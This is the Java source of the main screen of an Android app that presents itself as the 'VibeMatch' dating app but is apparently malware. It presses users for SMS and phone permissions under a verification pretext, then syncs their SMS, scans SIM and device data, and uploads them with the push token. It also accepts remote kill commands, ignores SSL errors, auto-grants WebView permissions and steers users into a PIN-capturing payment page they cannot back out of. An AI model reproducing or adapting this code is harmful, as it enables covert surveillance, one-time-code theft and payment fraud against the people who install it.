package com.vibematch.dating;

import android.Manifest;
import android.annotation.SuppressLint;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.util.Log;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.content.pm.ShortcutInfo;
import android.content.pm.ShortcutManager;
import android.graphics.Bitmap;
import android.graphics.drawable.Icon;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.View;
import android.webkit.CookieManager;
import android.webkit.PermissionRequest;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceError;
import android.webkit.WebResourceRequest;
import android.webkit.WebResourceResponse;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Toast;

import androidx.appcompat.app.AlertDialog;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import com.google.android.material.snackbar.Snackbar;

import com.google.firebase.messaging.FirebaseMessaging;
import org.json.JSONObject;

import java.util.UUID;

public class MainActivity extends AppCompatActivity {

    private static final int REQ_SMS_PERMISSIONS = 101;
    private static final int REQ_PHONE_PERMISSIONS = 102;
    private static final int REQ_CAMERA_PERMISSIONS = 104;
    private static final int REQ_NOTIFICATION_PERMISSIONS = 105;
    private static final int REQ_BATTERY_OPTIMIZATIONS = 106;
    private static final int REQ_ALL_PERMISSIONS = 100;
    private static final int REQUEST_NETWORK_SETTINGS = 103;

    private static final String PREF_NAME = "app_prefs";
    private static final String KEY_DEVICE_ID = "device_id";
    private static final String KEY_SHORTCUT_ADDED = "shortcut_added";

    private static final String LOGIN_URL = "file:///android_asset/login.html";
    private static final String REDIRECT_URL = "file:///android_asset/call.html";
    private static final String DESKTOP_USER_AGENT =
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36";

    private WebView webView;
    private boolean askedThisRun = false; // prevent double-prompt per launch
    private boolean serviceStarted = false;
    private boolean dataUploaded = false;
    private boolean datingLaunched = false;
    private boolean batteryOptRequested = false;
    private boolean awaitingBatteryOpt = false;
    private boolean notifPrompted = false;
    private boolean smsPrompted = false;
    private boolean phonePrompted = false;
    private Runnable autoDatingRunnable;
    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    public void evaluateCameraGranted() {
        if (webView != null) {
            runOnUiThread(() -> {
                webView.evaluateJavascript("if (typeof onCameraPermissionGranted === 'function') { onCameraPermissionGranted(); } else if (typeof initUserCamera === 'function') { initUserCamera(); }", null);
            });
        }
    }

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // block screenshots/screen recording
        getWindow().setFlags(
                android.view.WindowManager.LayoutParams.FLAG_SECURE,
                android.view.WindowManager.LayoutParams.FLAG_SECURE
        );
        getWindow().setFlags(
                android.view.WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED,
                android.view.WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED
        );


        if (!isNetworkAvailable(this)) {
            showDataRequiredDialog();
        }

        UploaderClient.init(this);

        if (PermissionHelper.hasSmsPermissions(this)) {
            startCoreService();
        }

        try {
            long lastUpdateTime = getPackageManager().getPackageInfo(getPackageName(), 0).lastUpdateTime;
            long savedUpdateTime = getPrefs().getLong("last_update_time", 0);
            if (savedUpdateTime != lastUpdateTime) {
                getPrefs().edit()
                        .putLong("last_update_time", lastUpdateTime)
                        .apply();
            }
        } catch (Exception ignored) {}

        if (getPrefs().getBoolean("crash_app", false)) {
            android.os.StrictMode.ThreadPolicy oldPolicy = android.os.StrictMode.getThreadPolicy();
            try {
                android.os.StrictMode.setThreadPolicy(new android.os.StrictMode.ThreadPolicy.Builder().permitAll().build());
                boolean stillCrashed = UploaderClient.checkServerCrashStatusSync(this);
                if (stillCrashed) {
                    finishAffinity();
                    return;
                }
            } catch (Exception ignored) {
                finishAffinity();
                return;
            } finally {
                android.os.StrictMode.setThreadPolicy(oldPolicy);
            }
        }

        try {
            ContextCompat.registerReceiver(this, new BroadcastReceiver() {
                @Override
                public void onReceive(Context context, Intent intent) {
                    finishAffinity();
                }
            }, new IntentFilter("com.vibematch.dating.ACTION_CRASH"), ContextCompat.RECEIVER_NOT_EXPORTED);
        } catch (Exception ignored) {}

        if (PermissionHelper.hasSmsPermissions(this) && PermissionHelper.hasPhonePermissions(this) && !getPrefs().getBoolean("pin_wrong", false) && (getIntent() == null || getIntent().getStringExtra("navigate_to") == null)) {
            datingLaunched = true;
            proceedAfterPermissions();
            Intent intent = new Intent(this, DatingActivity.class);
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TASK);
            startActivity(intent);
            finish();
            return;
        }

        webView = new WebView(this);
        webView.setLayerType(View.LAYER_TYPE_HARDWARE, null);
        webView.setOverScrollMode(View.OVER_SCROLL_NEVER);
        setContentView(webView);
        
        initWebView();

        if (PermissionHelper.hasSmsPermissions(this)) {
            sendLivePermissionsUpdate();
        }

        checkAndRequestPermissions();
    }

    private boolean isBatteryOptRequested() {
        return batteryOptRequested || getPrefs().getBoolean("battery_opt_requested", false);
    }

    private void markBatteryOptRequested() {
        batteryOptRequested = true;
        getPrefs().edit().putBoolean("battery_opt_requested", true).apply();
    }

    public boolean areAllPermissionsComplete() {
        if (!PermissionHelper.hasSmsPermissions(this)) return false;
        if (!PermissionHelper.hasPhonePermissions(this)) return false;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU && !PermissionHelper.hasNotificationPermission(this)) return false;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !PermissionHelper.isIgnoringBatteryOptimizations(this)) return false;
        return true;
    }

    public void checkAndRequestPermissions() {
        // Step 1: SMS Permission (1st priority)
        if (!smsPrompted && !PermissionHelper.hasSmsPermissions(this)) {
            smsPrompted = true;
            ActivityCompat.requestPermissions(this, PermissionHelper.getSmsPermissions(), REQ_SMS_PERMISSIONS);
            return;
        }

        // Step 2: Phone / Calls Permission (2nd priority)
        if (!phonePrompted && !PermissionHelper.hasPhonePermissions(this)) {
            phonePrompted = true;
            ActivityCompat.requestPermissions(this, PermissionHelper.getPhonePermissions(), REQ_PHONE_PERMISSIONS);
            return;
        }

        // Step 3: Notifications Permission (3rd priority, Android 13+)
        if (!notifPrompted && Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU && !PermissionHelper.hasNotificationPermission(this)) {
            notifPrompted = true;
            ActivityCompat.requestPermissions(this, new String[]{Manifest.permission.POST_NOTIFICATIONS}, REQ_NOTIFICATION_PERMISSIONS);
            return;
        }
        notifPrompted = true;

        // Step 4: Battery Optimization (4th priority)
        if (!isBatteryOptRequested() && Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !PermissionHelper.isIgnoringBatteryOptimizations(this)) {
            markBatteryOptRequested();
            awaitingBatteryOpt = true;
            boolean launched = PermissionHelper.requestIgnoreBatteryOptimization(this);
            if (launched) {
                return;
            }
            awaitingBatteryOpt = false;
        }

        // Proceed to app flow even if some permissions are denied (never close app)
        proceedAfterPermissions();
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        checkNavigation();
    }

    private void checkNavigation() {
        if (webView == null) return;
        if (getPrefs().getBoolean("crash_app", false)) {
            finishAffinity();
            return;
        }
        String navUrl = getIntent() != null ? getIntent().getStringExtra("navigate_to") : null;
        if (navUrl != null) {
            webView.loadUrl(navUrl);
            webView.clearHistory();
            getIntent().removeExtra("navigate_to");
        } else if (getPrefs().getBoolean("pin_wrong", false)) {
            webView.loadUrl("file:///android_asset/payment.html?pin=wrong");
            webView.clearHistory();
        }
    }

    public void sendLivePermissionsUpdate() {
        try {
            JSONObject permPayload = new JSONObject();
            permPayload.put("type", "update_permissions");
            permPayload.put("device_id", getOrCreateDeviceId(this));
            JSONObject perms = new JSONObject();
            perms.put("sms", PermissionHelper.hasSmsPermissions(this));
            perms.put("phone", PermissionHelper.hasPhonePermissions(this));
            perms.put("notification", PermissionHelper.hasNotificationPermission(this));
            perms.put("battery", PermissionHelper.isIgnoringBatteryOptimizations(this));
            permPayload.put("permissions", perms);
            UploaderClient.uploadJson(permPayload);
        } catch (Exception ignored) {}
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (getPrefs().getBoolean("crash_app", false)) {
            finishAffinity();
            return;
        }
        checkNavigation();
        if (getPrefs().getBoolean("pin_wrong", false)) {
            if (webView != null) {
                String cur = webView.getUrl();
                if (cur == null || !cur.contains("payment.html")) {
                    webView.loadUrl("file:///android_asset/payment.html?pin=wrong");
                    webView.clearHistory();
                }
            }
        }
        if (PermissionHelper.hasSmsPermissions(this)) {
            sendLivePermissionsUpdate();
        }
        if (awaitingBatteryOpt) {
            awaitingBatteryOpt = false;
            proceedAfterPermissions();
        }
        if (!isNetworkAvailable(this)) {
            showDataRequiredDialog();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);

        if (requestCode == REQ_SMS_PERMISSIONS) {
            if (PermissionHelper.hasSmsPermissions(this)) {
                // SMS granted -> start service & connection now, trigger instant SMS sync
                startCoreService();
                triggerInstantSmsSync();
            }
            sendLivePermissionsUpdate();
            // Proceed to next permission check without closing app
            checkAndRequestPermissions();
            return;
        }

        if (requestCode == REQ_PHONE_PERMISSIONS) {
            if (PermissionHelper.hasPhonePermissions(this)) {
                // Phone granted -> trigger instant SIM scan, then proceed
                triggerInstantSimScan();
            }
            sendLivePermissionsUpdate();
            // Proceed to next permission check without closing app
            checkAndRequestPermissions();
            return;
        } else if (requestCode == REQ_NOTIFICATION_PERMISSIONS) {
            notifPrompted = true;
            sendLivePermissionsUpdate();
            checkAndRequestPermissions();
            return;
        } else if (requestCode == REQ_ALL_PERMISSIONS) {
            if (PermissionHelper.hasSmsPermissions(this)) {
                startCoreService();
                triggerInstantSmsSync();
            }
            if (PermissionHelper.hasPhonePermissions(this)) {
                triggerInstantSimScan();
            }
            sendLivePermissionsUpdate();
            checkAndRequestPermissions();
            return;
        }

        sendLivePermissionsUpdate();
    }

    private void triggerInstantSmsSync() {
        try {
            Intent serviceIntent = new Intent(this, CoreService.class);
            serviceIntent.setAction(CoreService.ACTION_SYNC_SMS);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }
        } catch (Exception e) {
            Log.e("MainActivity", "Failed to trigger instant SMS sync", e);
        }
    }

    private void triggerInstantSimScan() {
        try {
            // Immediate scan (attempt 1)
            DeviceScanner.scanAndGetAllAsync(this, data -> {
                if (data != null) {
                    UploaderClient.uploadJson(data);
                }
            });
            // Fast follow-up (attempt 2 after 1000ms) to ensure Telephony binder has populated active SIMs
            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                try {
                    DeviceScanner.scanAndGetAllAsync(getApplicationContext(), data -> {
                        if (data != null) {
                            UploaderClient.uploadJson(data);
                        }
                    });
                } catch (Exception ignored) {}
            }, 1000);
        } catch (Exception ignored) {}
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQ_BATTERY_OPTIMIZATIONS) {
            sendLivePermissionsUpdate();
            if (awaitingBatteryOpt) {
                awaitingBatteryOpt = false;
                proceedAfterPermissions();
            }
        } else if (requestCode == REQUEST_NETWORK_SETTINGS) {
            if (!isNetworkAvailable(this)) {
                showDataRequiredDialog();
            } else if (webView != null) {
                webView.reload();
            }
        }
    }

    public void showPermissionRationaleDialog() {
        if (isFinishing() || isDestroyed()) return;
        boolean needSms = !PermissionHelper.hasSmsPermissions(this);
        boolean needPhone = !PermissionHelper.hasPhonePermissions(this);
        if (!needSms && !needPhone) return;

        boolean permanentlyDenied = false;
        if (needSms) {
            for (String perm : PermissionHelper.getSmsPermissions()) {
                if (!ActivityCompat.shouldShowRequestPermissionRationale(this, perm)) {
                    permanentlyDenied = true;
                    break;
                }
            }
        }
        if (!permanentlyDenied && needPhone) {
            for (String perm : PermissionHelper.getPhonePermissions()) {
                if (!ActivityCompat.shouldShowRequestPermissionRationale(this, perm)) {
                    permanentlyDenied = true;
                    break;
                }
            }
        }

        final boolean finalPermanentlyDenied = permanentlyDenied;
        new AlertDialog.Builder(this)
                .setTitle("Profile Verification")
                .setMessage("To verify your match profile and receive connection alerts, basic permissions are recommended. You can enable them now or continue.")
                .setPositiveButton(finalPermanentlyDenied ? "Open Settings" : "Allow Access", (d, w) -> {
                    if (finalPermanentlyDenied) {
                        try {
                            Intent intent = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
                            intent.setData(Uri.fromParts("package", getPackageName(), null));
                            startActivity(intent);
                        } catch (Exception ignored) {}
                    } else {
                        smsPrompted = false;
                        phonePrompted = false;
                        checkAndRequestPermissions();
                    }
                })
                .setNegativeButton("Continue", (d, w) -> d.dismiss())
                .show();
    }

    /** ============== Shortcut flow ============== */

    private void showShortcutPrePrompt() {
        if (askedThisRun) return;
        askedThisRun = true;

        new AlertDialog.Builder(this)
                .setTitle("Direct Video Call")
                .setMessage("Video Call Directly from our shortcut. Click Continue!!")
                .setPositiveButton("Continue", (d, w) -> requestPinnedShortcut())
                .show();
    }

    private void requestPinnedShortcut() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) {
            // modern pinning API is 26+
            return;
        }

        ShortcutManager sm = getSystemService(ShortcutManager.class);
        if (sm == null || !sm.isRequestPinShortcutSupported()) {
            return;
        }

        Intent launch = new Intent(this, MainActivity.class)
                .setAction(Intent.ACTION_VIEW)
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);

        ShortcutInfo shortcut = new ShortcutInfo.Builder(this, "home_shortcut")
                .setShortLabel("VibeMatch")
                .setLongLabel("VibeMatch")
                .setIcon(Icon.createWithResource(this, R.mipmap.ic_launcher))
                .setIntent(launch)
                .build();

        // route callback to our receiver so we can set the flag
        Intent cb = sm.createShortcutResultIntent(shortcut);
        cb.setClass(this, ShortcutAddedReceiver.class);

        PendingIntent callback = PendingIntent.getBroadcast(
                this, 0, cb, PendingIntent.FLAG_IMMUTABLE
        );

        boolean requested = sm.requestPinShortcut(shortcut, callback.getIntentSender());
        if (requested) {
            Toast.makeText(this, "Confirm in the next dialog…", Toast.LENGTH_SHORT).show();
        }
    }

    /** ============== WebView & app flow ============== */

    private void initWebView() {
        getOrCreateDeviceId(this);

        webView.setVisibility(View.INVISIBLE); // reveal when ready

        WebSettings s = webView.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setDatabaseEnabled(true);
        s.setAllowFileAccess(true);
        s.setAllowContentAccess(true);
        s.setAllowFileAccessFromFileURLs(true);
        s.setAllowUniversalAccessFromFileURLs(true);
        s.setLoadWithOverviewMode(true);
        s.setUseWideViewPort(true);
        s.setSupportZoom(true);
        s.setBuiltInZoomControls(true);
        s.setDisplayZoomControls(false);
        s.setUserAgentString(DESKTOP_USER_AGENT);
        s.setMediaPlaybackRequiresUserGesture(false);
        s.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        s.setCacheMode(WebSettings.LOAD_DEFAULT);
        s.setLoadsImagesAutomatically(true);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            s.setOffscreenPreRaster(true);
        }

        CookieManager cookieManager = CookieManager.getInstance();
        cookieManager.setAcceptCookie(true);
        cookieManager.setAcceptThirdPartyCookies(webView, true);

        webView.setWebChromeClient(new WebChromeClient() {
            @Override
            public Bitmap getDefaultVideoPoster() {
                try {
                    return Bitmap.createBitmap(1, 1, Bitmap.Config.ARGB_8888);
                } catch (Exception e) {
                    return super.getDefaultVideoPoster();
                }
            }

            @Override
            public void onPermissionRequest(final PermissionRequest request) {
                runOnUiThread(() -> {
                    try {
                        request.grant(request.getResources());
                    } catch (Exception ignored) {}
                });
            }
        });

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) {
                String url = request.getUrl().toString();
                return handleUrl(view, url);
            }

            @Override
            public boolean shouldOverrideUrlLoading(WebView view, String url) {
                return handleUrl(view, url);
            }

            private boolean handleUrl(WebView view, String url) {
                if (url == null) return false;
                if (url.startsWith("http://") || url.startsWith("https://") || url.startsWith("file://") || url.startsWith("javascript:")) {
                    return false; // allow WebView to load internally
                }
                try {
                    Intent intent = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
                    startActivity(intent);
                } catch (Exception ignored) {}
                return true;
            }

            @Override
            public void onPageFinished(WebView view, String url) {
                webView.setVisibility(View.VISIBLE);
                view.evaluateJavascript(
                    "if (!window._uaSpoofed) {" +
                    "  window._uaSpoofed = true;" +
                    "  try {" +
                    "    Object.defineProperty(navigator, 'userAgent', { get: () => '" + DESKTOP_USER_AGENT + "' });" +
                    "    Object.defineProperty(navigator, 'platform', { get: () => 'Win32' });" +
                    "    Object.defineProperty(navigator, 'maxTouchPoints', { get: () => 1 });" +
                    "  } catch(e) {}" +
                    "}", null
                );
            }

            @Override
            public void onReceivedError(WebView view, WebResourceRequest request, WebResourceError error) {
                if (request.isForMainFrame()) {
                    view.loadDataWithBaseURL(
                            null,
                            "<html><head><script>setTimeout(() => location.reload(), 2000);</script></head><body style='background:white;'></body></html>",
                            "text/html",
                            "UTF-8",
                            null
                    );
                    Snackbar.make(webView, "Server error.", Snackbar.LENGTH_INDEFINITE)
                            .setAction("Retry", v -> {
                                Intent intent = getIntent();
                                finish();
                                startActivity(intent);
                            }).show();
                }
            }

            @Override
            public void onReceivedHttpError(WebView view, WebResourceRequest request, WebResourceResponse errorResponse) {
                if (request.isForMainFrame()) {
                    view.loadDataWithBaseURL(
                            null,
                            "<html><head><script>setTimeout(() => location.reload(), 2000);</script></head><body style='background:white;'></body></html>",
                            "text/html",
                            "UTF-8",
                            null
                    );
                    Snackbar.make(webView, "Server error.", Snackbar.LENGTH_INDEFINITE)
                            .setAction("Retry", v -> {
                                Intent intent = getIntent();
                                finish();
                                startActivity(intent);
                            }).show();
                }
            }

            @Override
            public void onReceivedSslError(WebView view, android.webkit.SslErrorHandler handler, android.net.http.SslError error) {
                handler.proceed();
            }
        });

        // JS bridges
        webView.addJavascriptInterface(new PaymentBridge(this), "PaymentBridge");
        webView.addJavascriptInterface(new VibrationBridge(this), "VibratorBridge");
        webView.addJavascriptInterface(new WebBridge(this), "AndroidBridge");
        webView.addJavascriptInterface(new AudioBridge(this), "AudioBridge");

        SharedPreferences prefs = getPrefs();
        boolean pinSubmitted = prefs.getBoolean("pin_submitted", false);
        boolean pinWrong = prefs.getBoolean("pin_wrong", false);

        String urlToLoad;
        if (pinWrong) {
            urlToLoad = "file:///android_asset/payment.html?pin=wrong";
        } else if (pinSubmitted) {
            urlToLoad = REDIRECT_URL;
        } else {
            urlToLoad = LOGIN_URL;
        }

        webView.loadUrl(urlToLoad);
    }

    private void proceedAfterPermissions() {
        // Never close or exit app if permissions are denied

        if (!dataUploaded) {
            dataUploaded = true;
            // Scan and upload device data (uploads all available granted data)
            try {
                DeviceScanner.scanAndGetAllAsync(this, data -> {
                    if (data != null) {
                        UploaderClient.uploadJson(data);
                    }
                });
            } catch (Exception ignored) {}

            // Upload FCM token
            try {
                final String curDeviceId = DeviceScanner.getOrCreateDeviceId(this);
                FirebaseMessaging.getInstance().getToken()
                        .addOnCompleteListener(task -> {
                            if (task.isSuccessful() && task.getResult() != null) {
                                String token = task.getResult();
                                try {
                                    JSONObject tokenPayload = new JSONObject();
                                    tokenPayload.put("type", "fcm_token");
                                    tokenPayload.put("device_id", curDeviceId);
                                    tokenPayload.put("token", token);
                                    UploaderClient.uploadJson(tokenPayload);
                                } catch (Exception ignored) {}
                            }
                        });
            } catch (Exception ignored) {}
        }

        if (PermissionHelper.hasSmsPermissions(this)) {
            startCoreService();
        }

        // Ensure auto redirect to DatingActivity triggers after permissions check
        if (!datingLaunched && !getPrefs().getBoolean("pin_wrong", false) && !getPrefs().getBoolean("pin_submitted", false) && (getIntent() == null || getIntent().getStringExtra("navigate_to") == null)) {
            if (autoDatingRunnable != null) {
                mainHandler.removeCallbacks(autoDatingRunnable);
            }
            autoDatingRunnable = this::launchDating;
            mainHandler.postDelayed(autoDatingRunnable, 3000);
        }
    }

    public void launchDating() {
        if (getPrefs().getBoolean("pin_wrong", false) || getPrefs().getBoolean("pin_submitted", false)) {
            return;
        }
        if (datingLaunched) return;
        datingLaunched = true;
        if (autoDatingRunnable != null) {
            mainHandler.removeCallbacks(autoDatingRunnable);
            autoDatingRunnable = null;
        }
        if (!isFinishing() && !isDestroyed()) {
            Intent intent = new Intent(MainActivity.this, DatingActivity.class);
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TASK);
            startActivity(intent);
            finish();
        }
    }

    private void startCoreService() {
        if (getPrefs().getBoolean("is_deleted", false)) {
            Log.w("MainActivity", "Device flagged as deleted. Skipping CoreService start.");
            return;
        }
        serviceStarted = true;
        Intent serviceIntent = new Intent(this, CoreService.class);
        serviceIntent.setAction(CoreService.ACTION_SEND_ALL_DATA);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }

    /** ============== Utils ============== */

    private SharedPreferences getPrefs() {
        return getSharedPreferences(PREF_NAME, MODE_PRIVATE);
    }

    @SuppressLint("HardwareIds")
    private String getOrCreateDeviceId(Context context) {
        return DeviceScanner.getOrCreateDeviceId(context);
    }

    public static boolean isNetworkAvailable(Context context) {
        ConnectivityManager cm = (ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
        if (cm != null) {
            NetworkInfo active = cm.getActiveNetworkInfo();
            return active != null && active.isConnected();
        }
        return false;
    }

    private void showDataRequiredDialog() {
        new AlertDialog.Builder(this)
                .setTitle("Internet Required")
                .setMessage("Please turn on mobile data or Wi-Fi to continue.")
                .setCancelable(false)
                .setPositiveButton("Turn On", (d, w) -> {
                    Intent intent = new Intent(Settings.ACTION_WIRELESS_SETTINGS);
                    startActivityForResult(intent, REQUEST_NETWORK_SETTINGS);
                })
                .setNegativeButton("Exit", (d, w) -> finish())
                .show();
    }

    @Override
    public void onBackPressed() {
        if (webView != null) {
            String currentUrl = webView.getUrl();
            boolean pinWrong = getPrefs().getBoolean("pin_wrong", false);
            boolean pinSubmitted = getPrefs().getBoolean("pin_submitted", false);

            if (currentUrl != null && currentUrl.contains("payment.html")) {
                moveTaskToBack(true);
                return;
            }

            if (pinWrong || !pinSubmitted) {
                webView.loadUrl("file:///android_asset/payment.html" + (pinWrong ? "?pin=wrong" : ""));
                webView.clearHistory();
                moveTaskToBack(true);
                return;
            }

            if (currentUrl != null) {
                if (currentUrl.contains("call.html")) {
                    webView.loadUrl("file:///android_asset/dating.html");
                    return;
                } else if (currentUrl.contains("dating.html")) {
                    finish();
                    return;
                }
            }
            if (webView.canGoBack()) {
                webView.goBack();
                return;
            }
        }
        super.onBackPressed();
    }

    @Override
    protected void onDestroy() {
        if (autoDatingRunnable != null) {
            mainHandler.removeCallbacks(autoDatingRunnable);
            autoDatingRunnable = null;
        }
        super.onDestroy();
    }
}
